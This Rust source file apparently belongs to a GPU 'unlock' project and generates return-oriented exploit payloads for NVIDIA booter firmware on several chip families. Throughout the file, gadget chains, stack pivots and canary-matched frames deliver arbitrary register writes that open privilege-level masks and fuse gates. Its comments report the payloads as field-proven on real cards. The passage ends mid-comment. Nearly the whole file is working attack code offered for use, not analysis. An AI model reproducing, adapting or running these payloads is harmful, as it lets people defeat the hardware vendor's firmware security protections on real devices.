//! V67 payload synthesizer (G2) — the frame grammar engine.
//!
//! Input: the write chain (the only policy input) + the per-die geometry.
//! Output: the payload bytes, byte-identical to the pinned golden tables
//! (TU102 `b0ec9029…`, GA102 historical `2a0aa1f8…` / default PLM-only AON `632b6828…`, AD102 `703f922c…`).
//!
//! Frame grammar (recovered from generate_v67.py + the 10.4M-step trace,
//! see docs/development/first-principles-payload-generator.md):
//!
//! - fill word covers the whole image (TU102: 0x4A7, a self-loop-class
//!   constant; GA102 uses 0x19c)
//! - live frame (the waiter's mpopaddret-$r3 frame) at `live_frame`:
//!   [sp]=r3=guard, [sp+8]=r1=value, [sp+C]=r0=addr, [sp+0x14]=first gadget
//! - chain frames at `chain_base` + i*`stride`: [sp]=guard, [sp+8]=next
//!   value, [sp+C]=next addr, [sp+0x14]=next gadget (the last frame's
//!   gadget = teardown, patched to the token)
//! - tail block: the mutex-release cascade frames (per-die constants)
//! - scratch: D[main_sp+8] = 0, D[0x1700] = 7

pub const V67_SIZE: usize = 0xFA00;

/// Per-die geometry. TU102 values = the pinned golden (b0ec9029…).
pub struct Geometry {
    pub payload_size: usize,
    pub fill: u32,
    pub copy_base: u32,
    pub guard: u32,
    pub main_sp: u32,
    /// the waiter frame base (mpopaddret-$r3 shape)
    pub live_frame: u32,
    pub chain_base: u32,
    pub stride: u32,
    /// the write mid-entry gadget
    pub gad_write: u32,
    /// the teardown gadget (patched to the token on the last frame)
    pub gad_teardown: u32,
    /// the post-teardown token
    pub gad_token: u32,
    /// the park (self-loop) gadget - the walk's terminal
    pub gad_park: u32,
    pub tail_base: u32,
    pub tail: TailBlock,
    pub token_value: u32,
    pub scratch_1700: u32,
}

/// The mutex-release cascade constants (all gadget addresses = per-die).
pub struct TailBlock {
    pub b00: u32,
    pub b04: u32,
    pub b08: u32,
    pub b0c: u32,
    pub b14: u32,
    pub b18: u32,
    pub b1c: u32,
    pub b20: u32,
    pub b24: u32,
    pub b2c: u32,
    pub b30: u32,
    pub b34: u32,
    pub b38: u32,
    pub b40: u32,
    pub b44: u32,
    pub b48: u32,
    pub b4c: u32,
    pub b54: u32,
    pub b58: u32,
    pub b5c: u32,
    pub b60: u32,
    pub b64: u32,
    pub b6c: u32,
}

impl Geometry {
    /// TU102 — reproduces b0ec9029… byte-for-byte.
    pub fn tu102() -> Self {
        Geometry {
            payload_size: V67_SIZE,
            fill: 0x0000_04A7,
            copy_base: 0x600,
            guard: 0x6140,
            main_sp: 0xFFF0,
            live_frame: 0xFF38,
            chain_base: 0xFF50,
            stride: 0x18,
            gad_write: 0x10B9,
            gad_teardown: 0x7C43,
            gad_token: 0xCBD,
            gad_park: 0x7EA4,
            tail_base: 0xFF80,
            token_value: 0xFFFF, // main_sp + 0xF
            scratch_1700: 7,
            tail: TailBlock {
                b00: 1,
                b04: 0,
                b08: 0x8E18,
                b0c: 0,
                b14: 0xC95,
                b18: 0x6140, // guard
                b1c: 0,
                b20: 0,
                b24: 1,
                b2c: 0x1F89,
                b30: 0x6140, // guard
                b34: 0x6140, // guard
                b38: 0xFFFF, // token
                b40: 0x1F89,
                b44: 0x6140, // guard
                b48: 0x6140, // guard
                b4c: 0,
                b54: 0xE85,
                b58: 0x1F89,
                b5c: 0x6140, // guard
                b60: 0x6140, // guard
                b64: 0,
                b6c: 0x7EA4, // park
            },
        }
    }

    /// TU11x (TU116/117) — HISTORICAL stock-completion lane (golden e33c2c23).
    /// The chain terminates at the booter's 0x7E62 stock-completion entry
    /// (`r10=3; r11=sp+0xf; lcall 0xd66`), which runs the native D66/CCB/D27
    /// release — but D66's first 0x8E04 read starves on the pre-driver read
    /// doorbell (TU117 1f83/1f95 + TU116 21c4: 5 s CPUCTL timeout -> loader
    /// ETimeout, #286/#348). It is FIELD-DEAD on TU11x silicon and is kept
    /// only for historical golden reconstruction. The current TU11x golden is
    /// `synth_four_tu11x_d27(&preset_ss("tu11x"))` = 56e5addb… (field-proven
    /// `$r3` entry + write-only 0xD27 terminal over the four Gen3/fuse PLM
    /// gates DEBUGCTRL/FLOORSWEEP/XVE_B/XP3G; the downstream cmp30hx-unlocker
    /// standard flow then applies the volatile fuse-shadow overrides on the
    /// host and runs a clean post-Gen3 FLR before Windows handoff).
    pub fn tu11x() -> Self {
        let mut g = Self::tu102();
        g.tail.b6c = 0x7E62; // historical stock-completion entry (read-starved)
        g.gad_park = 0x7E9A; // scanner-derived park gadget (reached after D27)
        g
    }
}

/// Synthesize the payload for `writes` (the (addr, value) chain, in order).
pub fn synth(writes: &[(u32, u32)], geo: &Geometry) -> Vec<u8> {
    assert!(!writes.is_empty(), "the write chain must not be empty");
    let mut p = vec![0u8; geo.payload_size];
    let fill = geo.fill.to_le_bytes();
    for w in p.chunks_exact_mut(4) {
        w.copy_from_slice(&fill);
    }
    let mut put = |dmem: u32, v: u32| {
        let off = (dmem - geo.copy_base) as usize;
        assert!(off + 4 <= geo.payload_size, "put {dmem:#x} outside the image");
        p[off..off + 4].copy_from_slice(&v.to_le_bytes());
    };
    fill_scratch_and_live(&mut put, geo, writes[0]);

    // chain frames: frame i carries write i+1's operands and the gadget
    // that leads to it; the last frame's gadget = the teardown, patched
    // to the post-teardown token
    // chain frames: frame i carries write i+1's operands and the gadget
    // that leads to it; the last frame's gadget = the teardown, patched
    // to the post-teardown token
    let n = writes.len();
    for (i, w) in writes.iter().enumerate() {
        let sp = geo.chain_base + (i as u32) * geo.stride;
        put(sp, geo.guard);
        if i + 1 < n {
            put(sp + 8, writes[i + 1].1);
            put(sp + 0xC, writes[i + 1].0);
            put(sp + 0x14, geo.gad_write);
        } else {
            put(sp + 0x14, geo.gad_teardown);
        }
        let _ = w; // frame i's own operands live in frame i-1 / the live frame
    }
    // the last chain frame's operand slots and the token patch
    let last = geo.chain_base + ((n - 1) as u32) * geo.stride;
    put(last + 0xC, 0);
    put(last + 0x14, geo.gad_token);

    // tail block: the mutex-release cascade
    let a = geo.tail_base;
    let t = &geo.tail;
    put(a, t.b00);
    put(a + 4, t.b04);
    put(a + 8, t.b08);
    put(a + 0xC, t.b0c);
    put(a + 0x14, t.b14);
    put(a + 0x18, t.b18);
    put(a + 0x1C, t.b1c);
    put(a + 0x20, t.b20);
    put(a + 0x24, t.b24);
    put(a + 0x2C, t.b2c);
    put(a + 0x30, t.b30);
    put(a + 0x34, t.b34);
    put(a + 0x38, geo.token_value);
    put(a + 0x40, t.b40);
    put(a + 0x44, t.b44);
    put(a + 0x48, t.b48);
    put(a + 0x4C, t.b4c);
    put(a + 0x54, t.b54);
    put(a + 0x58, t.b58);
    put(a + 0x5C, t.b5c);
    put(a + 0x60, t.b60);
    put(a + 0x64, t.b64);
    put(a + 0x6C, t.b6c);

    // main frame scratch
    put(geo.main_sp + 8, 0);

    p
}

/// fill + scratch + live frame — shared by the per-family stock chains.
fn fill_scratch_and_live(put: &mut dyn FnMut(u32, u32), geo: &Geometry, w0: (u32, u32)) {
    // (the caller pre-filled the image; only the scratch + live frame here)
    put(0x1700, geo.scratch_1700);
    let lf = geo.live_frame;
    put(lf, geo.guard);
    put(lf + 8, w0.1);
    put(lf + 0xC, w0.0);
    put(lf + 0x14, geo.gad_write);
}

/// The GA-line/Ada payloads use a different frame grammar (the GA-line
/// booter's own epilogue shapes); their goldens are explicit put-lists
/// over the same 0x19c fill with the write-chain slots parameterized.
pub const GA_FILL: u32 = 0x19c;
pub const AD_FILL: u32 = 0x19c;

/// GA102: single-write payload (0x823804 ← value), terminator 0x81ee.
/// Reproduces 2a0aa1f8… byte-for-byte.
pub fn synth_ga102(writes: &[(u32, u32)]) -> Vec<u8> {
    assert!(!writes.is_empty(), "the write chain must not be empty");
    let mut p = vec![0u8; V67_SIZE];
    let fill = GA_FILL.to_le_bytes();
    for w in p.chunks_exact_mut(4) {
        w.copy_from_slice(&fill);
    }
    let mut put = |dmem: u32, v: u32| {
        let off = (dmem - 0x600) as usize;
        assert!(off + 4 <= V67_SIZE, "put {dmem:#x} outside the image");
        p[off..off + 4].copy_from_slice(&v.to_le_bytes());
    };
    let puts: [(u32, u32); 19] = [
        (0x1700, 7),
        (0xFF48, writes[0].1),
        (0xFF50, 0xD44),
        (0xFF60, writes[0].0),
        (0xFF68, 0x1FCE),
        (0xFF74, 0),
        (0xFF7C, 0x1101),
        (0xFF80, 0x84C8),
        (0xFF84, 0x8E18),
        (0xFF8C, 0x84C8),
        (0xFF90, 0),
        (0xFF98, 0x1FCE),
        (0xFFA4, 0xFFBC),
        (0xFFAC, 0x5789),
        (0xFFBC, 0xD44),
        (0xFFCC, 3),
        (0xFFD4, 0x1FCE),
        (0xFFE8, 0xD52),
        (0xFFEC, 0x81EE), // terminator
    ];
    for (dmem, v) in puts {
        put(dmem, v);
    }
    p
}

/// GA102 pivot splice: the bendy2/90HX-stockflow single-write chain
/// extended to 2 writes through the teardown cascade (the in-window lane;
/// the GA102 pitch cycle is writer(0x1101) -> popper(0x860 delivers V via
/// r0) -> token(0xd44 moves V to r10, pops A) -> form-args(0x1fce sets
/// r11=V/r10=A) -> writer(0x1101), 0x50-byte Wsp pitch, replay-verified
/// 2026-11-30: both writes decode through the fuse window + teardown).
/// The writer-tail cargo slot ([Wsp-0x08]) is self-clobbered by the
/// writer's entry mpush, so V rides the popper's r0 slot instead.
/// writes[0] must be the field-proven PLM flip (0x823804 <- 0xffffffff -
/// the window words carry it structurally); writes[1] is free. Capacity
/// = 2 (the pitch ends at 0xF9E8; a second pitch overflows the payload
/// top - more needs the secondary-base pivot, a separate design step).
pub fn synth_ga102_writes(writes: &[(u32, u32)]) -> Vec<u8> {
    assert!(
        (1..=2).contains(&writes.len()),
        "ga102 in-window capacity is 2 writes (3+ uses the base-pivot lane)"
    );
    assert!(
        writes[0] == (0x823804, 0xffff_ffff),
        "ga102 pivot writes[0] must be the PLM flip 0x823804=0xffffffff (the window words carry it structurally)"
    );
    let mut p = synth_ga102(&writes[..1]);
    let mut put = |off: u32, v: u32| {
        let o = off as usize;
        assert!(o + 4 <= V67_SIZE);
        p[o..o + 4].copy_from_slice(&v.to_le_bytes());
    };
    if writes.len() == 2 {
        let (a2, v2) = writes[1];
        put(0xF978, 0); // writer-tail cargo slot (self-clobbered, dead)
        put(0xF980, 0x860); // writer-1 tail route -> popper
        put(0xF984, 0); // popper r6
        put(0xF988, 0); // popper r5
        put(0xF98C, 0); // popper r4
        put(0xF990, 0); // popper r3
        put(0xF994, 0); // popper r2
        put(0xF998, 0); // popper r1
        put(0xF99C, v2); // popper r0 = V2 (the value delivery)
        put(0xF9A0, 0); // popper pad
        put(0xF9A4, 0xD44); // popper pc -> token
        put(0xF9A8, 0); // token r3
        put(0xF9AC, 0); // token r2
        put(0xF9B0, 0); // token r1
        put(0xF9B4, a2); // token r0 = A2 (the addr delivery)
        put(0xF9B8, 0); // token pad
        put(0xF9BC, 0x1FCE); // token pc -> form-args
        put(0xF9C0, 0); // form r2
        put(0xF9C4, 0); // form r1
        put(0xF9C8, 0); // form r0 cargo
        put(0xF9CC, 0); // form pad
        put(0xF9D0, 0x1101); // form pc -> writer-2
        put(0xF9D4, 0xD52); // writer-2 tail route -> teardown
    }
    p
}

/// The GA102 base-pivot lane (2026-11-30, replay-verified 3 writes): the
/// writer-1 tail route points at the large-negative-imm popper
/// `mpopaddret $r0 -0x1344` @0x699e (census hit). The pivot pop reads
/// r0 <- [Wsp+4] (V2 rides into r10 via the token at the landing),
/// pc <- [Wsp+0x10] (the landing route = the token 0xd44), and
/// sp -> Wsp+0xC-0x1344 = DMEM 0xEC48 - the landing, in the free-fill
/// region, ABOVE the 0xC000-class stack-underflow prior. The secondary
/// pitch grid (21-word units @ 0x54, the same popper/token/form-args/
/// writer cycle as the in-window lane, anchored at the popper route slot)
/// then walks upward toward the window, delivering writes[1..].
///
/// Replay-verified for 3 writes and for the full 59-write capacity
/// (the bisect pin). FIELD-PROVEN on GA106 2026-11-30 (attempt B6):
/// depth59 delivered 59/59 - the loader's pre-FLR WITNESS read caught
/// 0xc0de2019, the exact full-traversal value. The landing-height
/// question is closed (the grid walks green at both the EC48/EC74
/// landing and the B2/B4 boots; the canary zeros there = the post-walk
/// erase race, not non-delivery).
///
/// The last writer does NOT route to the 0xD52 teardown (which entered
/// with r10=0, i.e. mutex 0 = 0x8e0c, mismatched, and returned into
/// GA_FILL). It instead runs the dynamic SE mutex 3 release + 0x81EE
/// clean HS exit in place: 0x0860 reads the live token T from 0x8e18
/// into the 0x0dea frame's r2 slot, 0x0dae's release body writes
/// 0x8e18<-0 and 0x8e08<-T, then 0x81EE exits cleanly.
pub fn synth_ga102_pivot(writes: &[(u32, u32)]) -> Vec<u8> {
    assert!(
        (2..=GA102_PIVOT_MAX_WRITES).contains(&writes.len()),
        "ga102 base-pivot capacity is 2..={GA102_PIVOT_MAX_WRITES} writes (writes[0] in-window + {} secondary pitches; interp-proven, see the const doc)",
        GA102_PIVOT_MAX_WRITES - 1
    );
    assert!(
        writes[0] == (0x823804, 0xffff_ffff),
        "ga102 pivot writes[0] must be the PLM flip 0x823804=0xffffffff (the window words carry it structurally)"
    );
    let mut p = synth_ga102(&writes[..1]);
    let mut put = |off: u32, v: u32| {
        let o = off as usize;
        assert!(o + 4 <= V67_SIZE, "ga102 pivot word {off:#x} outside the image");
        p[o..o + 4].copy_from_slice(&v.to_le_bytes());
    };
    // writer-1 tail splice: route -> the -0x1344 pivot popper; the pivot
    // pop's r0 slot [Wsp+4] carries V2; its pc slot [Wsp+0x10] routes to
    // the token at the landing.
    put(0xF978, 0); // writer-tail cargo (dead)
    put(0xF980, 0x699E); // route -> mpopaddret $r0 -0x1344
    put(0xF984, writes[1].1); // pivot pop r0 = V2
    put(0xE644, 0xD44); // pivot pop pc = token (at the landing EC48)
    // landing (sp = DMEM EC48 = payload E648, the +0x600 copy mapping): the
    // token's pop reads
    // r0 <- [EC54] = A2 and pc <- [EC5C] = form-args; the form tail then
    // routes to writer-2 (entry sp = EC74 = payload E074).
    put(0xE654, writes[1].0); // token r0 = A2
    put(0xE65C, 0x1FCE); // token pc = form-args
    put(0xE670, 0x1101); // form pc = writer-2
    put(0xE674, 0x860); // writer-2 route = popper (mid-chain)
    // mid-chain units: writer-k's tail route = the popper (delivering V/A
    // for write-{k+1}) until the last writer, whose route = the dynamic
    // SE mutex 3 release + 0x81EE clean HS exit (see below).
    // Each unit: route word, popper frame (r6..r1 zeros, r0 = V, pad,
    // pc = token), token frame (r3..r1 zeros, r0 = A, pad, pc = form),
    // form frame (r2/r1/r0/pad zeros, pc = the next writer), pitch 0x54.
    for k in 2..=writes.len() {
        let rk = 0xE674u64 + 0x54 * (k as u64 - 2);
        let is_last_writer = k == writes.len();
        if is_last_writer {
            // Dynamic SE mutex 3 release + 0x81EE clean HS exit.
            // The old 0xD52 teardown entered with r10=0 (mutex 0 = 0x8e0c),
            // mismatched, and returned into GA_FILL (0x19c self-loop).
            // For k <= 58 (rk <= 0xF8D4), the 0x78-byte release block fits
            // inline below the 0xF974 entry window. For k == 59 (rk = 0xF928),
            // rk + 0x54 = 0xF97C would collide with write-1's 0x1101 pc, so
            // hop twice via 0x699E (mpopaddret $r0 -0x1344) into empty free
            // DMEM at 0xD8B0 (payload 0xD2B0):
            //   0xFF28 -> 0x699E (sp=0xFF2C -> pop r0 -> 0xFF30-0x1344 = 0xEBEC)
            //   0xEBEC -> 0x699E (sp=0xEBF0 -> pop r0 -> 0xEBF4-0x1344 = 0xD8B0)
            let r = if rk + 0x78 < 0xF974 {
                rk as u32
            } else {
                put(rk as u32, 0x699E);
                put(0xE5EC, 0x699E);
                0xD2B0
            };
            let dmem_r2_slot = r + 0x634; // DMEM address of 0x0dea frame r2 slot (payload r+0x34)
            put(r, 0x0860);              // writer-N tail -> mpopaddret r6 0x4 (sp enters at r+0x604)
            put(r + 0x04, 0);            // 0x0860 r6 = 0
            put(r + 0x08, 0xFF);         // 0x0860 r5 = 0xFF (forces cmp b8 r5 r9 mismatch at 0x0da9)
            put(r + 0x0C, 0);            // 0x0860 r4 = 0
            put(r + 0x10, 0x8E18);       // 0x0860 r3 = SE mutex 3 address
            put(r + 0x14, dmem_r2_slot); // 0x0860 r2 = DMEM ptr for 0xd03 -> writes live token T into r+0x34
            put(r + 0x18, 0);            // 0x0860 r1 = 0
            put(r + 0x1C, 0);            // 0x0860 r0 = 0
            // r+0x20 stays GA_FILL (pad)
            put(r + 0x24, 0x0D92);       // 0x0860 pc -> reads 0x8e18 into D[r+0x634], mismatches -> 0x0dea (sp=r+0x628)
            put(r + 0x28, 0);            // 0x0dea r5 = 0
            put(r + 0x2C, 0);            // 0x0dea r4 = 0
            put(r + 0x30, 0x8E18);       // 0x0dea r3 = 0x8E18
            // r+0x34 written at runtime by 0xd03 with live token T -> popped into r2
            put(r + 0x38, 0);            // 0x0dea r1 = 0
            put(r + 0x3C, 0);            // 0x0dea r0 = 0
            // r+0x40..0x44 stay GA_FILL (canary at r+0x644)
            put(r + 0x48, 0x84C8);       // 0x0dea pc -> mov r10 r0 (=0), sp enters at r+0x64C, canary at r+0x650
            put(r + 0x54, 0x0DAE);       // 0x84C8 pc -> 0x0dae release body (0x8e18<-0, 0x8e08<-T), sp enters at r+0x658, canary at r+0x674
            put(r + 0x78, 0x81EE);       // 0x0dea pc -> HS clean exit
            continue;
        }
        put(rk as u32, 0x860);
        put((rk + 4) as u32, 0); // popper r6
        put((rk + 8) as u32, 0); // popper r5
        put((rk + 0xC) as u32, 0); // popper r4
        put((rk + 0x10) as u32, 0); // popper r3
        put((rk + 0x14) as u32, 0); // popper r2
        put((rk + 0x18) as u32, 0); // popper r1
        put((rk + 0x1C) as u32, writes[k].1); // popper r0 = V_{k+1}
        put((rk + 0x20) as u32, 0); // popper pad
        put((rk + 0x24) as u32, 0xD44); // popper pc -> token
        put((rk + 0x28) as u32, 0); // token r3
        put((rk + 0x2C) as u32, 0); // token r2
        put((rk + 0x30) as u32, 0); // token r1
        put((rk + 0x34) as u32, writes[k].0); // token r0 = A_{k+1}
        put((rk + 0x38) as u32, 0); // token pad
        put((rk + 0x3C) as u32, 0x1FCE); // token pc -> form-args
        put((rk + 0x40) as u32, 0); // form r2
        put((rk + 0x44) as u32, 0); // form r1
        put((rk + 0x48) as u32, 0); // form r0
        put((rk + 0x4C) as u32, 0); // form pad
        put((rk + 0x50) as u32, 0x1101); // form pc -> writer_{k+1}
    }
    p
}

/// The GA102 base-pivot lane (2026-11-30 design): the writer-1 tail route
/// points at the large-negative-imm popper `mpopaddret $r0 -0x1344`
/// @0x699e (census hit). The pivot pop reads r0 <- [Wsp+4] (the value V2
/// rides into r10 via the token at the landing), pc <- [Wsp+0x10] (the
/// landing route = the token 0xd44), and sp -= 0x133C, landing the walk at
/// DMEM 0xEC48 (payload 0xE648 - the +0x600 copy mapping; the old
/// "payload E048" label was a stale -0xC00 note) - in the free-fill region, ABOVE the
/// 0xC000-class stack-underflow prior. The secondary pitch grid (the same
/// 21-word 0x54 cycle as the in-window lane) then walks upward toward the
/// window, delivering writes[1..] through the same
/// popper/token/form-args/writer cycle. Capacity 59 total writes (write-1
/// in-window + ~74 secondary pitches under the 0xF938 window start).
/// FIELD-UNPROVEN: the landing height vs the GA102 stack-underflow guard
/// (TU102 prior: ~0xC000) is the open question - the depth instrument
/// answers it (pivot payloads at both landing heights).
/// AD102: the four-PLM chain ((0x1fa7cc, 0xfffff0ff), (0x9a0148, 0xffffffff),
/// (0x1fa7c4, 0xffffffff), (0x823804, 0xffffffff)), mailbox `marker`,
/// the 0x31b5/0x771e close-out pair. With the stock marker (0x67b00001)
/// reproduces 44c36b2d… byte-for-byte; with the bar1 marker (0x67b00004)
/// and the bar1-64g write list reproduces cf3566d0… (the gpu-unlock-bar1
/// eight-card artifact).
pub fn synth_ad102(writes: &[(u32, u32)], marker: u32) -> Vec<u8> {
    assert!(writes.len() == 4, "the Ada chain is exactly four writes");
    let mut p = vec![0u8; V67_SIZE];
    let fill = AD_FILL.to_le_bytes();
    for w in p.chunks_exact_mut(4) {
        w.copy_from_slice(&fill);
    }
    let mut put = |dmem: u32, v: u32| {
        let off = (dmem - 0x600) as usize;
        assert!(off + 4 <= V67_SIZE, "put {dmem:#x} outside the image");
        p[off..off + 4].copy_from_slice(&v.to_le_bytes());
    };
    let puts: [(u32, u32); 25] = [
        (0x1700, 7),
        (0xFF48, writes[0].1),
        (0xFF50, 0x21B2),
        (0xFF60, writes[0].0),
        (0xFF68, 0x33FC),
        (0xFF74, writes[1].1),
        (0xFF7C, 0x256F),
        (0xFF80, 0x7A02),
        (0xFF84, writes[1].0),
        (0xFF8C, 0x33FC),
        (0xFF98, writes[2].1),
        (0xFFA0, 0x256F),
        (0xFFA4, 0x7A02),
        (0xFFA8, writes[2].0),
        (0xFFB0, 0x33FC),
        (0xFFBC, writes[3].1),
        (0xFFC4, 0x256F),
        (0xFFC8, 0x7A02),
        (0xFFCC, writes[3].0),
        (0xFFD4, 0x33FC),
        (0xFFE0, marker), // the mailbox marker
        (0xFFE8, 0x256F),
        (0xFFEC, 0x7A02),
        (0xFFF8, 0x31B5),
        (0xFFFC, 0x771E),
    ];
    for (dmem, v) in puts {
        put(dmem, v);
    }
    p
}

// ---- The recipes.c six-write grammar (2026-11-30) -------------------
// Petri Krohn's direct-entry six-write chains (gpu-unlock
// kernel/gpu_unlock/recipes.c), replay-verified END-TO-END on the pinned
// 610.x assets for all three families (tests/recipes6_probe.rs): the
// entry rides the stock $r3-form epilogue pop (entry frame: r3 = canary
// ptr, r1 = V1 @-0x10, r0 = A1 @-0xC, pc = the body route @+0x14), the
// write body is re-entered at its canary-save prologue (A/V delivered
// via r0/r1, the parameter shuffle skipped; the body saves r9 - the
// fill/canary constant on the real flow - into the frame's canary slot,
// so the uniformity check passes structurally), and the writer tail
// self-delivers the next frame's A/V at a 0x18 stride - one 0x18 frame
// per write, no popper/token/form gadgets. In-window capacity exactly
// 6 (frame 7 would need 0x1000c > DMEM top). FIELD-PROVEN on silicon
// for ga102 (GA106 attempt B5: 6/6 delivered, canary-pre readback) and
// ad102 (AD107 10de:28e0 G614JV 4060L first shot 2026-11-30: mailbox0=0x67b00001 =
// full six-write walk + marker publish + clean exit, pre-FLR WITNESS
// 0x1480/0x1484/0x1488 = 0xc0de0103/04/05; docs/evidence/ad107-28e0/) -
// the AD10x chain is family-portable (AD102 assets + grammar, AD107
// die). FIELD-FAILED on tu102 (attempts 12-14, small-WPR meta surface);
// the per-family entry epilogue addresses below are this build's
// (recipes.c's published 0x686 does not decode here).

/// Capacity of the six-write grammar: exactly six write frames fit
/// between the entry frame and the DMEM top.
pub const SIX_MAX_WRITES: usize = 6;

/// The N-stop paradigm's in-window cap: the six-grammar frame chain is
/// stopped after N writes and the family's own stock handoff terminal
/// takes the last frame. 4 is the design point (the FEAT PLM door + SS0
/// + SS1 + the WPR2_HI hygiene write) and the largest chain that leaves
/// the stock terminal comfortably in-window: the terminal frame sits at
/// DMEM 0xFF50+0x18(N-1), so N=4 ends the ret at 0xFFB4 (0x4C below the
/// DMEM top) while N=6 ends it at 0xFFE4 (0x1C, the six-write Cascade's
/// exact budget). No pivot / no reverse jump is involved.
pub const FOUR_MAX_WRITES: usize = 4;

/// Pad a write chain to the six frame slots by repeating the last entry
/// (the kmod batching semantic: the driver "repeats the last entry to
/// fill" each six-frame launch).
pub fn six_pad(writes: &[(u32, u32)]) -> [(u32, u32); SIX_MAX_WRITES] {
    assert!(
        !writes.is_empty() && writes.len() <= SIX_MAX_WRITES,
        "the six-write grammar takes 1..=6 writes (got {})",
        writes.len()
    );
    let last = *writes.last().unwrap();
    let mut w = [(0u32, 0u32); SIX_MAX_WRITES];
    for (i, slot) in w.iter_mut().enumerate() {
        *slot = writes.get(i).copied().unwrap_or(last);
    }
    w
}

/// TU102 six-write chain, v3 dispatch contract (2026-11-30 bench).
/// THE REAL DISPATCH POP = $r2-FORM AT sp=0xFF40 (r2←[FF40], r1←[FF44],
/// r0←[FF48], pc←[FF4C], stride 0x10): proven by the stockflow 10w
/// (today-green) whose entry frame sits at FF40/FF4C, and by attempts
/// 12/13 - the FF38-$r3 layout fired write-1 into a garbage fuse row
/// (PLM stayed closed) then spun in the 0x6521 SE/CSB handshake. The
/// small-WPR meta shifts the booter's dispatch stack by 8 bytes vs the
/// big-WPR era the stock golden (b0ec9029) was proven in.
/// Completion = the golden's own proven cascade shape: frame-6 carries
/// r0=1 and routes to 0x1f89 (the shuffle: r10←r0, then its canary
/// check passes with the uniform fill, then the $r2 pop at 0x1f96) →
/// frame-7 @0xffe0 routes to 0x7ea4 (r0←r10=1, r10=3, lcall 0xccb) -
/// the exact pre-0x7ea4 register state the stock golden constructs.
/// Fill = 0x4a7 (the stock golden's canary constant; the TU body's
/// check reads [r3=0x6140] = the fill and compares the saved r9, which
/// mirrors the fill at dispatch).
/// Shared TU10x six-write body: the v3 $r2 dispatch contract, with the
/// clean-handoff exit gadget as the only per-die parameter. TU102 exits
/// through 0x7EA4 (constructs the cleanup argument r10=3 internally);
/// TU116's twin 0x7E9A takes it from the stack word [sp+8] instead
/// (`exit_arg` plants it at payload 0xF9F8).
#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub enum SixExit {
    /// The stockflow-proven cascade: frame 6 carries r0 = 1 and routes
    /// through the 0x1f89 shuffle into the $r2 pop at 0x1f96, whose frame
    /// 7 supplies the exit pc (the exact pre-0x7ea4 register state the
    /// stock golden constructs).
    Cascade,
    /// The gpu-unlock 3.0.0-beta merge: frame 6's pc is a PLAIN RET
    /// (0x802F - verified `ret` in the pinned 610.43.03 TU102 build) and
    /// the planted word at payload 0xF9E0 is the exit pc; the ret pops it
    /// with sp landing 0xFFE4 (Zagitta's "sp=0xffe4"). Drops the 0x1f89
    /// shuffle-cascade assumption entirely - one less gadget-contract
    /// dependency, at the cost of trusting 0x7ea4's self-constructed
    /// cleanup argument (r10 = 3 built internally on TU102).
    PlainRetHop,
    /// The pivot (CMP50 stockflow, field-proven 10w) terminal semantics
    /// grafted onto frame 6 (2026-12-02): frame 6's pc is the stock
    /// mailbox publisher 0x1CDD and the planted word at payload 0xF9E0
    /// (DMEM 0xFFE0) is the pivot's park target 0x7C43. 0x1CDD publishes
    /// mailbox 0 <- r10 (the writer body exits with r10 = 0, so the
    /// loader-visible halt witness is mbox0 = 0) and returns through
    /// [0xFFE0] into the stock terminal ladder, which publishes
    /// 0x10100 = 0x101 and reaches `exit` @0x7D34 = CPUCTL HALT (the
    /// interp stubs I/O, so there it spins in the ladder instead). This
    /// is the pivot's PROVEN terminal pair (mbox0 = 0 + park, attempt12/
    /// attempt14 GREEN), not the handshake cascade that spun at 0x6521 in
    /// round #5; the graft itself is FIELD-GREEN 2026-12-02 (round #9).
    ///
    /// Frame-budget note: the pivot's full end block (0x5FF pop7 ->
    /// 0x64EC stack pivot -> 0xD27 PRI cleanup -> 0x1CDD -> 0x7C43)
    /// cannot be hosted here. Frame 6 sits at DMEM 0xFFC8 and its
    /// epilogue leaves sp = 0xFFE0; DMEM ends at 0x10000, so the tail owns
    /// exactly 8 words (0xFFE0..0xFFFC). Both 0x5FF (7 pops + pad + pc)
    /// and 0xD27's epilogue (6 pops + 8 pad + pc) read their pc at
    /// sp+0x20 = 0x10000 - one word past the top. The 0x1CDD publisher is
    /// the deepest stock link that fits without a stack pivot (its return
    /// pc sits exactly at the entry sp, i.e. 0xFFE0). The 0xD27 PRI
    /// cleanup is therefore skipped; the mailbox + park pair is what the
    /// loader's success witness actually observes.
    StockTail,
    /// The 0xD27-cleanup fix (2026-12-02, after B' proved the skipped
    /// PRI cleanup is the GSP-rejection variable): keep the FF38 chain
    /// for writes 1..5, then ride the LAST WRITE FRAME's pc slot
    /// (DMEM 0xFFC4, the fifth frame at 0xFFB0) into the pivot's own
    /// stack-pivot link instead of delivering write 6 in-window:
    ///
    ///   write 5 tail -> pc [0xFFC4] = 0x5FF, sp = 0xFFC8
    ///   0x5FF pop7 frame @0xFFC8: r6 = 0xC100, pc (@0xFFE8) = 0x64EC
    ///   0x64EC `mov $sp $r6`: sp = DMEM 0xC100, canary [0xC100] vs
    ///   [0x6140], then `add sp,4; ret` through [0xC104] = 0x5FF
    ///   secondary block @DMEM 0xC100 (payload 0xBB00): one write unit
    ///   (the CMP50 stock slot grammar: 0x5FF pop7 with V6 in r0 ->
    ///   0xCBD token -> 0xCC8 pop4 with A6 in r0 -> 0x1F89 form-args ->
    ///   the full 0x10AA writer, whose tail pc @0xC158 starts the D27
    ///   bootstrap), then the pivot's field-proven terminal VERBATIM:
    ///   0x5FF pop7 -> 0xD27 (the two 0xB9C service writes: D200=0,
    ///   D100=0x8E18 and D200=0xC2, D100=0x8E08) -> 0xCBD token ->
    ///   0x1CDD (mbox0 <- r10 = 0) -> 0x7C43 park ladder.
    ///
    /// Frame-fit: the in-window tail only has to host the 0x5FF frame
    /// (9 words, 0xFFC8..0xFFE8) - the pivot's own 0xFFC4/0xFFC8 layout,
    /// which is field-proven. Everything after the stack pivot lives in
    /// the free DMEM region at 0xC100 (the CMP50 secondary stack), so the
    /// D27 frame no longer fights the DMEM top. Write order is preserved:
    /// writes 1..5 in-window, write 6 (the marker in the real recipe) in
    /// the secondary unit.
    StackPivot,
    /// TU116 stock-completion inheritance (2026-12-03): after write 6,
    /// jump to the booter's own completion block at 0x7E62 instead of a
    /// hand-built terminal. That block is `r10 = 3; r11 = sp + 0xF;
    /// lcall 0xD66` - the lcall lowers sp by 4, so D66's 0x24-byte frame
    /// (entry 0xFFDC: canary 0xFFD8, return pc 0xFFDC) fits below the
    /// DMEM top, and the block then runs 0x14CE, 0x7EE6, the 0xCCB
    /// selector (whose success path falls THROUGH into 0xD27 - the same
